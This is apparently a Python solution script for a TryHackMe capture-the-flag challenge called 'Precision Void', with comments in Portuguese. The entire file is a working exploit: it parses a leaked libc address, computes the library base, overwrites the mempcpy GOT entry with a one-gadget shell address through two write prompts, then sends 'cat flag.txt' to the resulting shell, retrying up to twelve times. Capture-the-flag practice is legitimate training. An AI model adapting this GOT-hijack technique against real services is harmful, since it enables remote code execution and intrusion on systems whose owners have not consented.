#!/usr/bin/env python3
"""Explora a instância Precision Void usando apenas a biblioteca padrão."""

import argparse
import re
import socket
import struct
import sys
import time


STDOUT_OFFSET = 0x21A780
MEMPCPY_GOT_OFFSET = 0x219040
SHELL_GADGET_OFFSET = 0x10E2BA
SAFE_BSS_OFFSET = 0x227000


def recv_until(conn: socket.socket, marker: bytes) -> bytes:
    data = bytearray()
    while marker not in data:
        chunk = conn.recv(4096)
        if not chunk:
            raise EOFError(f"Conexão encerrada antes de {marker!r}: {data!r}")
        data.extend(chunk)
    return bytes(data)


def attempt(host: str, port: int) -> bytes:
    with socket.create_connection((host, port), timeout=8) as conn:
        greeting = recv_until(conn, b">> ")
        match = re.search(rb"Coordinates:\s*(0x[0-9a-fA-F]+)", greeting)
        if match is None:
            raise ValueError(f"Vazamento de stdout ausente: {greeting!r}")
        libc_base = int(match.group(1), 16) - STDOUT_OFFSET
        # Primeira escrita: redireciona uma chamada de mempcpy no caminho de perror.
        conn.sendall(str(libc_base + MEMPCPY_GOT_OFFSET).encode() + b"\n")
        recv_until(conn, b"First chance: ")
        conn.sendall(struct.pack("<Q", libc_base + SHELL_GADGET_OFFSET))

        # Segunda escrita válida: preserva o fluxo normal até perror.
        recv_until(conn, b">> ")
        conn.sendall(str(libc_base + SAFE_BSS_OFFSET).encode() + b"\n")
        recv_until(conn, b"Second chance: ")
        # Envia a escrita e o comando no mesmo bloco para o shell herdar a entrada.
        conn.sendall(b"ABCDEFGHcat flag.txt\nexit\n")
        conn.settimeout(1)
        data = bytearray()
        deadline = time.monotonic() + 3
        while time.monotonic() < deadline:
            try:
                chunk = conn.recv(4096)
            except socket.timeout:
                if re.search(rb"THM\{[^\r\n}]+\}", data):
                    break
                continue
            if not chunk:
                break
            data.extend(chunk)
        return bytes(data)


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("host", help="IP exibido na Lab Machine")
    parser.add_argument("--port", type=int, default=9004)
    parser.add_argument("--attempts", type=int, default=12,
                        help="máximo de tentativas (padrão: 12)")
    args = parser.parse_args()

    for number in range(1, args.attempts + 1):
        try:
            data = attempt(args.host, args.port)
        except (EOFError, OSError, ValueError) as exc:
            print(f"Tentativa {number}: {exc}", file=sys.stderr)
            continue
        if re.search(rb"THM\{[^\r\n}]+\}", data):
            sys.stdout.buffer.write(data)
            sys.stdout.buffer.flush()
            print(f"Flag encontrada na tentativa {number}.", file=sys.stderr)
            return 0
        print(f"Tentativa {number}: sem flag na saída.", file=sys.stderr)
    print("Não houve flag; confira o IP e os arquivos da sala.", file=sys.stderr)
    return 1


if __name__ == "__main__":
    raise SystemExit(main())
